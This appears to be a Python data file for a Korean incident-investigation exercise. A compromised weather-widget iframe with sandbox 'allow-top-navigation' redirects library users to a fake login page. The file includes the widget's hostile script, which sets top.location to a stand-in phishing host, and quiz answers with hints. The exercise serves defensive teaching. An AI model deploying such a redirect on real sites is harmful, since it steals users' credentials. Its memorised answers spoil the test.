"""사고 조사 연습의 여든세 번째 사건: 날씨 창에 붙인 sandbox의 allow-top-navigation이, 붙이기 전에는 있던 보호를 풀었다."""

TALK = """\
2028-10-17 20:05  시립 도서관

책을 예약하려던 이용자 (전화)
  "행사 안내를 읽고 있는데 화면이 저절로 로그인 화면으로 바뀌었어요. 아무것도 안 눌렀어요.
   회원 번호와 비밀번호를 넣었는데 다시 행사 안내로 돌아왔고요. 주소는 못 봤어요."

사이트를 맡은 하람
  "서버는 깨끗해요. 파일도 그대로고 접속 기록에도 이상한 게 없어요.
   바깥 것은 날씨 창 하나인데, 지난주에 sandbox를 붙여서 오히려 더 단단히 묶어 놨어요."

날씨 창을 만든 회사
  (전화가 없는 번호라고 나옵니다)
"""
PAGE = """\
GET /events HTTP/1.1
Host: www.city-library.example

HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
Content-Security-Policy: default-src 'self'; frame-src https://www.nalssi-widget.example

<h1>이번 달 행사</h1>
<p>10월 21일 그림책 읽기, 10월 28일 작가와의 만남</p>
<iframe src="https://www.nalssi-widget.example/w?city=11" title="오늘 날씨"
        sandbox="allow-scripts allow-top-navigation"></iframe>
"""
HISTORY = """\
# events.html의 바뀐 기록

2025-03-02  이전 담당자
  + <iframe src="https://www.nalssi-widget.example/w?city=11" title="오늘 날씨"></iframe>

2028-10-10 16:40  하람   "바깥 창에 sandbox 붙이기 (점검에서 나온 것)"
  - <iframe src="https://www.nalssi-widget.example/w?city=11" title="오늘 날씨"></iframe>
  + <iframe src="https://www.nalssi-widget.example/w?city=11" title="오늘 날씨"
  +         sandbox="allow-scripts allow-top-navigation"></iframe>
"""
WIDGET = """\
# nalssi-widget.example 도메인의 등록 정보
만든 날          2028-09-19     (전에 있던 등록은 2028-07-30에 끝남)

# 날씨 창이 지금 주는 HTML (10월 17일 20시 30분에 받음)
<p>서울 14도 맑음</p>
<script>
  setTimeout(function () {
    top.location = "https://city-library-login.example/?back=events";
  }, 8000);
</script>

# 하람의 브라우저 콘솔 기록 (10월 2일, 다른 문제를 찾다가 남겨 둔 것)
Unsafe attempt to initiate navigation for frame with origin 'https://www.city-library.example'
from frame with URL 'https://www.nalssi-widget.example/w?city=11'. The frame attempting navigation is
targeting its top-level window, but is neither same-origin with its target nor has it received a user gesture.
"""
CLUES = [
    ("단서 1. 세 사람의 말", "저녁에 걸려 온 전화와 사이트를 맡은 사람의 말입니다.", TALK, ""),
    ("단서 2. 행사 안내 화면", "10월 17일에 받은 응답입니다.", PAGE, "frame_tool"),
    ("단서 3. 파일이 바뀐 기록", "행사 안내 화면을 고친 것은 두 번뿐입니다.", HISTORY, ""),
    ("단서 4. 날씨 창", "창을 준 곳을 따로 알아본 것과, 지난번에 남겨 둔 콘솔 기록입니다.", WIDGET, ""),
]
QUESTIONS = [
    ("화면을 가짜 로그인으로 옮긴 코드는 어느 호스트에서 왔나요?", ["www.nalssi-widget.example", "nalssi-widget.example", "https://www.nalssi-widget.example"], "`top.location`을 바꾸는 줄이 어디에 있나요?", "`www.nalssi-widget.example`입니다. 도서관의 서버와 파일은 정말로 그대로였습니다. 바뀐 것은 안에 품은 남의 페이지입니다."),
    ("그 도메인을 지금 주인이 등록한 날은 언제인가요? 예) 2028-01-31", ["2028-09-19", "9월 19일", "2028년 9월 19일"], "단서 4의 등록 정보를 보세요.", "9월 19일입니다. 날씨 회사가 문을 닫아 7월 말에 등록이 끝났고, 다른 사람이 같은 이름을 샀습니다. 태그는 그대로인데 상대가 바뀌었습니다."),
    ("10월 2일에도 날씨 창은 화면을 옮기려고 했습니다. 그때 성공했나요? (예/아니오)", ["아니오", "아니요", "아니", "no"], "콘솔 기록은 무엇을 알리는 글인가요?", "브라우저가 막고 콘솔에 남겼습니다. 다른 출처의 창은 사람이 창 안을 누르기 전에는 바깥 페이지를 옮기지 못합니다. 이것은 `sandbox`가 없을 때의 기본 보호입니다."),
    ("그 보호를 푼 `sandbox` 값은 무엇인가요?", ["allow-top-navigation"], "10월 10일에 새로 생긴 두 낱말 가운데 화면을 옮기는 것과 관련된 것은?", "`allow-top-navigation`입니다. 품는 쪽이 직접 허락한다고 적은 것이라, 누르지 않아도 옮길 수 있게 됩니다. `sandbox`를 붙였는데 이 한 가지는 붙이기 전보다 넓어졌습니다."),
    ("가짜 화면으로 옮겨지기 시작할 수 있던 때는 언제부터인가요? 예) 2028-01-31", ["2028-10-10", "10월 10일", "2028년 10월 10일"], "도메인이 넘어간 날이 아니라, 옮기는 것이 허락된 날입니다.", "10월 10일 16시 40분부터입니다. 그전에도 창은 계속 시도했지만 막혔습니다. 알려야 할 이용자를 찾을 때 이 시각부터 봅니다."),
    ("날씨 창에 눌렀을 때만 화면을 옮기게 하려면 어떤 값을 적나요?", ["allow-top-navigation-by-user-activation"], "이름이 비슷한 값이 하나 더 있습니다. 화면 도구의 고치는 법을 보세요.", "`allow-top-navigation-by-user-activation`입니다. 다만 날씨를 보여 주는 데는 이것도 필요 없습니다. 필요 없는 것은 적지 않는 편이 낫습니다."),
]
STORY = [("7월 30일", "날씨 회사가 문을 닫고 도메인 등록이 끝납니다."), ("9월 19일", "다른 사람이 같은 도메인을 삽니다. 날씨는 그대로 보여 주면서 화면을 옮기는 코드를 넣습니다."), ("10월 2일", "브라우저가 이동을 막고 콘솔에 남깁니다. 다른 문제를 찾던 중이라 지나칩니다."),
         ("10월 10일", "점검 결과를 고치며 `sandbox`를 붙입니다. 함께 적은 `allow-top-navigation`이 기본 보호를 풉니다."), ("10월 17일", "이용자가 저절로 바뀐 화면에 회원 번호와 비밀번호를 넣습니다.")]
TODO = ["날씨 창을 바로 뺍니다. CSP의 `frame-src`에서도 그 주소를 지웁니다.", "10월 10일 16시 40분 뒤에 행사 안내를 연 이용자에게 알리고, 비밀번호를 바꾸게 합니다. 가짜 화면에 넣었는지 스스로 떠올릴 수 있게 그 화면의 주소와 모양을 함께 적습니다.",
        "가짜 로그인 사이트를 한국인터넷진흥원과 도메인 등록 회사에 신고합니다.", "사이트가 품거나 불러오는 바깥 도메인을 모두 적고, 만든 회사가 아직 있는지와 등록이 언제 끝나는지를 때마다 확인합니다.",
        "`sandbox`는 빈 채로 붙인 뒤 안 되는 것만 하나씩 더합니다. 인터넷에서 찾은 값을 한꺼번에 붙이지 않습니다.", "브라우저 콘솔의 막았다는 글은 공격이 시도되고 있다는 뜻일 수 있습니다. 신고받을 곳을 정해 모읍니다."]
